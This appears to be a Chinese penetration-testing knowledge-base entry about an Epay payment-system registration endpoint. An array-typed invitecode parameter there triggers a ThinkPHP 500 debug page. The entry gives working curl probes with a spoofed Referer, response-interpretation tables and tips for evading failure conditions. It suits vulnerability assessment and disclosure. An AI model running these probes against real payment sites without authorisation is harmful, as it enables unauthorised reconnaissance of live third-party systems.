# Epay/易支付 SPA 商户端 /user/auth/reg：invitecode 数组/对象入参 → ThinkPHP 未捕获异常 500 调试页

## 0. 一句话
Epay / 彩虹易支付系 Vue3 SPA 商户端的注册接口 `/user/auth/reg`，对 `invitecode` 做
`$invitecode[1]` 形式的格式预检，却**没有 is_string / is_array 类型守卫**：
传字符串或布尔时走正常业务分支（200，`邀请码不存在`），传数组或对象时直接触发
未捕获异常，返回 HTTP 500 的 ThinkPHP 调试页（`系统发生错误` + `Undefined array key 1`，6479B）。
调试页被裁剪过（无 path / trace / SQL / 配置），故只按 info-expose low 记；
但它同时证明**生产环境 APP_DEBUG 处于打开状态**，且该参数访问发生在短信码校验之前。

## 1. 前置条件
- 目标为 Epay 族 Vue3 SPA 商户端：`GET /user/` 返回 `<div id="app">` + `static/assets/index-<hash>.js`；
  老模板（`login.php` / `reg.php`）不适用本条，改走 kb#27611 等。
- 零账号、零 Cookie、零口令；但需**同域 Referer**（如 `https://<host>/user/auth/login`）越过前置 Referer 门。
- 其余注册参数需填全（email / phone / code / pwd / enc / csrf_token），否则先卡
  `{"code":400,"msg":"请确保各项不能为空"}` 参数门，看不到 invitecode 分支。
- `PHPSESSID` 与 `csrf_token` 按页面下发值成对带（本实测未单独做"去掉 csrf"的对照，故按必带处理；换新会话要重新取）。
- 通道铁律：`curl -sk --noproxy '*'` 直连；走平台 mitm 代理会 TLS EOF 或改写响应 → 全阴性假结论。
- 桌面 Chrome UA；串行 ≥3s。

## 2. 复现（三发定型）

```bash
H='https://<epay-spa-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 建会话 + 取页面下发的 csrf_token
curl -sS -k --noproxy '*' -c ck.txt -A "$UA" "$H/user/auth/login" -o lg.html
CSRF='<从页面/前端配置现取>'

C=(-sS -k --noproxy '*' -m 25 -A "$UA" -b ck.txt -X POST "$H/user/auth/reg" \
   -H 'Content-Type: application/json' \
   -H "Referer: $H/user/auth/login" -H 'X-Requested-With: XMLHttpRequest')

# ① 基线：invitecode 为字符串（走正常业务分支）
curl "${C[@]}" -d '{"email":"probe@example.com","phone":"","code":"000000","pwd":"<自建测试口令>","enc":"0","invitecode":"Zz9Qw8Er7Ty6","csrf_token":"'"$CSRF"'"}' \
     -w '\n[%{http_code} %{size_download}B]\n'
```

```
HTTP/1.1 200 OK
39 bytes
{"code":400,"msg":"邀请码不存在"}
```

```bash
# ② 主判据：只把 invitecode 改成数组
curl "${C[@]}" -d '{"email":"probe@example.com","phone":"","code":"000000","pwd":"<自建测试口令>","enc":"0","invitecode":["Zz9Qw8Er7Ty6"],"csrf_token":"'"$CSRF"'"}' \
     -w '\n[%{http_code} %{size_download}B]\n'
```

```
HTTP/1.1 500 Internal Server Error
6479 bytes
Content-Type: text/html; charset=utf-8
<title>系统发生错误</title>
<div class="info"><h1>Undefined array key 1</h1></div>
```

```bash
# ③ 对象形态同形（证明是类型守卫缺失，不是数组特例）
#    invitecode={"0":"Zz9Qw8Er7Ty6"} → 同 500/6479B 同 message
#    invitecode={"0":"Z","1":"z9Qw8Er7Ty6"} → 仍 500/6479B（异常在类型判定处，不是索引恰好缺失）

# ④ 阴性对照：布尔 / 字符串
#    invitecode=true → HTTP 200 / 39B {"code":400,"msg":"邀请码不存在"}
```

## 3. 判据矩阵

| 观测 | 含义 |
|---|---|
| 200 / 39B `{"code":400,"msg":"邀请码不存在"}` | 标量/布尔走正常业务分支（基线，必须先打） |
| **500 / ~6479B + `<h1>Undefined array key 1</h1>`** | **数组/对象穿透，缺类型守卫，且 APP_DEBUG 打开（本条命中）** |
| 500 且 >30KB / 含 `in <File>.php line N`、Database Config、trace | 同站另一种（完整版）调试模板 → 按源码/配置泄露另记更高危，见 kb#28188 |
| 200 / 48B `请确保各项不能为空` | 参数门未过：缺 email/phone/code/pwd/csrf，结论作废 |
| 200 / 48B `请重新获取验证码！` | 该实例把 code 门放在 invitecode 之前 → 本条不成立（见 kb#28205） |
| 403 / 9B `Forbidden` | 缺同域 Referer / X-Requested-With，头门未过 |
| 数组形态也 200 | 该实例已加 `is_string`/`is_array` 守卫，停手 |

## 4. 定性
- 根因：`invitecode` 存在 `$invitecode[1]` 式格式预检，但未做标量类型守卫；
  ThinkPHP 的异常处理器把 `Undefined array key 1` 直接渲染成调试页。
- 影响上限：匿名（仅需可伪造的同域 Referer 头）稳定触发 500 + 确认 APP_DEBUG 开启。
  调试页被裁剪，去 CSS 后只有 `系统发生错误` 和 message，无 path / trace / SQL / 版本 / 配置 ⇒ 不构成信息泄露，定 low。
- **不是注册绕过**：它不会让 invitecode 变成有效，也不能替代短信验证码；不要据此去猜邀请码或 code。
- 可观测的顺序信息：同一请求 `code=000000`（无效短信码）仍能到达 invitecode 处理分支 ⇒
  该格式预检在短信码校验之前执行。这是本端点一个稳定的"穿过前置门"观测点。

## 5. 常见失败原因
1. **走代理**：TLS EOF / 响应被改写 → 全阴性。必须 `--noproxy '*'`。
2. **其余参数没填全**：先卡 `请确保各项不能为空`，看不到 invitecode 分支。
3. **缺同域 Referer / X-Requested-With**：直接 403 或落到别的兜底页。
4. **复用了别的实例的 CSRF/会话**：csrf_token 与 PHPSESSID 需同会话成对取。
5. **命中 `请重新获取验证码！` 就以为没洞**：说明该部署把 code 门提前了，换入口或换实例再试。
6. **只看到 500 就写"源码泄露"**：必须先量体积并 grep path/trace/SQLSTATE，6479B 裁剪页不算泄露。

## 6. 与既有条目的关系（判重说明）
- **kb#28588**：`fe.i6ls.com /user/testpay/success` 的 `trade_no[]` → 同样 500/6479B/`Undefined array key 1`。
  同族**同现象但不同端点、不同参数**（testpay/success·trade_no vs auth/reg·invitecode），
  两处穿透点与前置门不同，不能互相替代；本条补的是注册接口这一路。
- **kb#28188**：同站 `/api.php` 的 `key[]` → 完整调试页（绝对路径/命名空间/源码行）。
  说明同一站点不同异常走**不同详略**的调试模板：本路由只有 h1 message，**不能因"没吐路径"就判 app_debug 关闭**。
- **kb#28205**（negative）：同族 `/user/auth/reg` 的 `code` 校验七形态零绕过 —— 本条的 500 不改变
  "reg 注册链拿不到有效短信码" 的结论，只作为类型校验 / 调试面探针使用。
- **kb#28528**：同类裁剪模板判据（仅 h1 message，无 Database Config/trace），可交叉参考。